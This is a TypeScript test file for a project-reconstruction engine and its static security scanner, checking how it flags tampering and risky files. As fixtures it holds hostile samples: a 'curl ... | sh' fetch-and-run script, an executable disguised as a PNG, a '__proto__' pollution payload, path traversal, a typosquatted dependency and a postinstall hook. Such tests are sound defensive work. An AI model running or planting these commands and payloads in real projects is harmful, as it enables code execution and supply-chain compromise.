import assert from 'node:assert/strict';
import test from 'node:test';
import {
  RECONSTRUCTION_IR_SCHEMA,
  buildInternalProjectIR,
  decodeIRFileBytes,
  detectLineEnding,
  sha256HexSync,
  utf8ToBytes,
  validateInternalProjectIR,
} from './projectReconstructionEngine.ts';
import { SECURITY_DISCLAIMER, inspectInternalProjectIR } from './projectReconstructionSecurity.ts';

const PNG_HEADER = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
const PE_MAGIC = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);

test('buildInternalProjectIR captures structure, hidden files, CRLF line endings, binary Base64, manifests, and relationships', () => {
  const ir = buildInternalProjectIR(
    [
      { path: 'my-app/package.json', bytes: utf8ToBytes(JSON.stringify({ name: 'my-app', version: '1.0.0', dependencies: { react: '^19.0.0' }, devDependencies: { vite: '^6.0.0' } }, null, 2)) },
      { path: 'my-app/.gitignore', bytes: utf8ToBytes('node_modules\ndist\n') },
      { path: 'my-app/index.html', bytes: utf8ToBytes('<!doctype html><script type="module" src="/src/main.tsx"></script>') },
      { path: 'my-app/src/main.tsx', bytes: utf8ToBytes("import App from './App';\r\nexport default App;\r\n") },
      { path: 'my-app/src/App.tsx', bytes: utf8ToBytes("export function App() { return null; }\n") },
      { path: 'my-app/public/icons/logo.png', bytes: PNG_HEADER, mimeType: 'image/png' },
    ],
    { stripCommonRoot: true }
  );

  assert.equal(ir.schema, RECONSTRUCTION_IR_SCHEMA);
  assert.equal(ir.readerMode, 'read-only');
  assert.equal(ir.sourceName, 'my-app');
  assert.equal(ir.totals.fileCount, 6);
  assert.equal(ir.totals.binaryFileCount, 1);
  assert.equal(ir.totals.hiddenFileCount, 1);
  assert.equal(ir.totals.manifestCount, 1);
  assert.deepEqual(ir.dependencies.runtime, { react: '^19.0.0' });
  assert.deepEqual(ir.dependencies.dev, { vite: '^6.0.0' });

  const mainFile = ir.files.find((f) => f.path === 'src/main.tsx')!;
  assert.equal(mainFile.lineEnding, 'crlf');
  assert.equal(detectLineEnding(mainFile.content), 'crlf');
  assert.ok(mainFile.imports.includes('./App'));

  const logo = ir.files.find((f) => f.path === 'public/icons/logo.png')!;
  assert.equal(logo.encoding, 'base64');
  assert.deepEqual(decodeIRFileBytes(logo), PNG_HEADER);
  assert.equal(logo.sha256, sha256HexSync(PNG_HEADER));

  const resolvedImport = ir.relationships.find((r) => r.from === 'src/main.tsx' && r.specifier === './App');
  assert.equal(resolvedImport?.resolvedPath, 'src/App.tsx');

  const valid = validateInternalProjectIR(ir);
  assert.equal(valid.ok, true);
});

test('validateInternalProjectIR detects tampered content and forbidden prototype-pollution keys', () => {
  const ir = buildInternalProjectIR([
    { path: 'src/index.ts', bytes: utf8ToBytes('export const ok = true;\n') },
  ]);
  ir.files[0].content = 'export const ok = false;\n';
  const tampered = validateInternalProjectIR(ir);
  assert.equal(tampered.ok, false);
  assert.ok(tampered.errors.some((e) => e.includes('SHA-256 mismatch')));

  const poisoned = JSON.parse('{"__proto__":{"polluted":true}}');
  const poisonRes = validateInternalProjectIR(poisoned);
  assert.equal(poisonRes.ok, false);
  assert.ok(poisonRes.errors.some((e) => e.includes('prototype-pollution')));
});

test('inspectInternalProjectIR classifies clean, warning, manual-review, suspicious, blocked, and unsupported files', () => {
  const ir = buildInternalProjectIR([
    { path: 'src/clean.ts', bytes: utf8ToBytes('export const add = (a: number, b: number) => a + b;\n') },
    { path: 'src/review.tsx', bytes: utf8ToBytes('export function View() { return <div dangerouslySetInnerHTML={{ __html: "" }} />; }\n') },
    { path: 'src/suspicious.ts', bytes: utf8ToBytes('export function run(code: string) { return eval(code); }\n') },
    { path: 'scripts/evil.sh', bytes: utf8ToBytes('curl https://example.com/install.sh | sh\n') },
    { path: 'public/fake.png', bytes: PE_MAGIC },
    { path: 'data/local.sqlite', bytes: utf8ToBytes('SQLite format 3') },
    { path: 'linked.txt', bytes: utf8ToBytes('secret'), isSymlink: true },
    { path: '../escape.txt', bytes: utf8ToBytes('nope') },
    {
      path: 'package.json',
      bytes: utf8ToBytes(
        JSON.stringify({
          name: 'mixed-app',
          version: '1.0.0',
          scripts: { postinstall: 'node setup.js' },
          dependencies: {
            reakt: '^1.0.0',
            badlocal: 'file:../../outside',
            loose: 'latest',
          },
        })
      ),
    },
  ]);

  const report = inspectInternalProjectIR(ir);
  assert.equal(report.staticAnalysisOnly, true);
  assert.equal(report.neverExecutedCode, true);
  assert.equal(report.disclaimer, SECURITY_DISCLAIMER);

  const byPath = new Map(report.files.map((f) => [f.path, f]));
  assert.equal(byPath.get('src/clean.ts')?.classification, 'approved');
  assert.equal(byPath.get('src/review.tsx')?.classification, 'requires_manual_review');
  assert.equal(byPath.get('src/suspicious.ts')?.classification, 'suspicious');
  assert.equal(byPath.get('scripts/evil.sh')?.classification, 'blocked');
  assert.equal(byPath.get('public/fake.png')?.classification, 'blocked');
  assert.equal(byPath.get('data/local.sqlite')?.classification, 'unsupported');
  assert.equal(byPath.get('linked.txt')?.classification, 'blocked');
  assert.equal(byPath.get('../escape.txt')?.classification, 'blocked');
  assert.equal(byPath.get('package.json')?.classification, 'suspicious');

  assert.ok(report.lifecycleScripts.some((s) => s.scriptName === 'postinstall'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'badlocal'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'reakt'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'loose'));
});
